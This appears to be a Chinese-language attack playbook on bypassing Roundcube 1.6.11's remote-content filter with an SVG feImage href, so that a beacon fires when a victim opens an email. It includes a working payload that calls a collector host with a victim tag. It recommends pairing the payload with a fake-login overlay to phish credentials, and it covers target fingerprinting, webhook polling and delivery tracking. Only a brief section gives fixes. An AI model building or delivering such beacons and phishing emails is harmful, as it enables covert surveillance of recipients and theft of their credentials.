# Roundcube 1.6.11 washtml 远程内容拦截绕过：SVG feImage href/xlink:href 放行 → 邮件打开信标（read receipt）

## 原理
Roundcube washtml 清洗器（rcube_washtml，allow_remote=false 默认策略）对远程内容的拦截覆盖
`<img src>`、style 内 `url()`、`<image href/xlink:href>`、`<use xlink:href>`（统一替换为
`blocked_src=/program/resources/blocked.gif`），但 **SVG filter 内 `<feImage>` 的 href / xlink:href
走 wash_link 分支，被当作普通链接放行**，清洗后原样保留外链。浏览器渲染清洗后 HTML 时按 SVG 规范
真实加载 feImage 引用的 URI → 攻击者收到邮件打开信标（谁、何时、什么客户端打开）。

## 前置条件
1. 目标 Roundcube 1.6.11（1.6.16/1.6.17 已修复：feImage href 同样被移除；1.6.12–1.6.15 未测）。
   指纹：页面源码 `var rcversion`（10611 = 1.6.11）或静态资源路径。
2. 远程内容默认拦截开启（allow_remote=false / 显示远程图片需手动点"加载"）——本绕过正是在该默认
   策略下成立（若 allow_remote=true 则远程内容本来就不拦，此"绕过"无意义）。
3. 攻击者可向受害者邮箱投递 HTML 邮件（任意外部发信/伪造发信）。

## 载荷（清洗层放行的最小信标）
```html
<svg xmlns="http://www.w3.org/2000/svg" width="2" height="2">
  <filter id="bf">
    <feImage href="https://COLLECTOR/beacon?m=open&t=VICTIM"/>
  </filter>
  <rect width="2" height="2" filter="url(#bf)"/>
</svg>
```
- `href` 与 `xlink:href` 两个变体在 1.6.11 清洗后均被保留；注意部分路径下 xlink:href 属性会被剥
  （标签留壳），**主信标用 href 变体**，可双写提高兼容性。
- 建议与假登录浮层（姊妹条目 roundcube-1611-css-overlay-phishing，CVE-2026-35544 fixed !important
  全视口浮层）同一封邮件组合：浮层钓凭据 + feImage 信标回执"已打开"。

## 复现与判据
1. **清洗层差分**（目标同版本官方源码 wash.php harness，allow_remote=false，blocked_src=/program/resources/blocked.gif）：
   `php wash.php 1.6.11 <base64(载荷)>`
   - 成立判据：输出完整保留 `<feImage href="...">` 与 `<rect … filter="url(#bf)">`，0 个 blocked 替换。
   - 修复版对照：1.6.16/1.6.17 同载荷 → feImage href 被移除/替换，animate 被 blocked（5 条 blocked 注释），
     `position:fixed !important` 也被降级 absolute —— 证明该 bypass 为 1.6.11 特有。
2. **渲染层取证**（真实浏览器内核）：WebKit 打开清洗后输出，`page.on("request")` 或服务端访问日志
   须捕获对 COLLECTOR 的真实 GET。本地验证可用 127.0.0.1 监听：命中 `/D?a=1`、`/E?a=1` 即信标外发。
3. **对照组（必做，排除"本地网络环境放行一切外链"的假阳性）**：同一清洗器 + 同一内核下
   `<img src=URL>` → 输出 `src="/program/resources/blocked.gif"` 且 0 请求。对照组不过
   （img 也没被拦）说明 allow_remote=true，前提不成立。

## 已证否的相邻路线（别再走）
- `<animate attributeName="style|fill" values="background:url(COLLECTOR)">`：1.6.11 清洗后 values
  虽保留，但 WebKit 实测 **0 请求** —— 不能当打开信标用（姊妹条目里"B 路线打远程资源"的说法据此修正，
  v2 载荷已用 feImage 替换 animate 族）。
- `<image href>` / `<image xlink:href>` / `<use xlink:href>`：均被替换 blocked.gif，0 请求。
- style `background-image:url(...)`：被改写为 blocked.gif，0 请求。

## 失败时常见原因
- 目标 ≥ 1.6.16 → feImage href 被移除，信标死。
- 邮件被显示为纯文本/作为附件 → 不触发 HTML 清洗渲染。
- allow_remote=true → "绕过"前提不成立（信标能发但不代表拦截被绕过）。
- xlink:href 被剥壳 → 换 href 变体。
- 收集端点鉴权方式用错（如 webhook.site 用 Api-Key 头会 403，需 Bearer <uuid>）——轮询请求落点用
  `GET https://webhook.site/token/<uuid>/requests?sorting=newest`（Header `Authorization: Bearer <uuid>`）。

## 判定与收口
- m=open 信标命中 = 本绕过端到端利用成功（目标已在 webmail 打开邮件）。
- 投递后 72h 零命中 = 按"已投递未触发"如实收口（可能是没打开/进垃圾箱/版本已修复，先复核版本指纹）。

## 修复建议
升级 Roundcube ≥1.6.17（feImage href/xlink:href 与 animate values 均被拦截）；或自定义 washtml
元素白名单移除 feImage；临时缓解可在 MTA/WAF 侧剥离邮件 HTML 中的 feImage 标签。

## 验证环境
本机 macOS + PHP 8.x（真实 roundcubemail-1.6.11/1.6.16/1.6.17 源码 wash.php harness）+
Playwright WebKit-2370 渲染 + 本地 127.0.0.1:18092 监听取证；2026-11-05 执行。目标侧仅版本指纹
（1.6.11）匹配，未在真实 webmail 会话中投递验证。
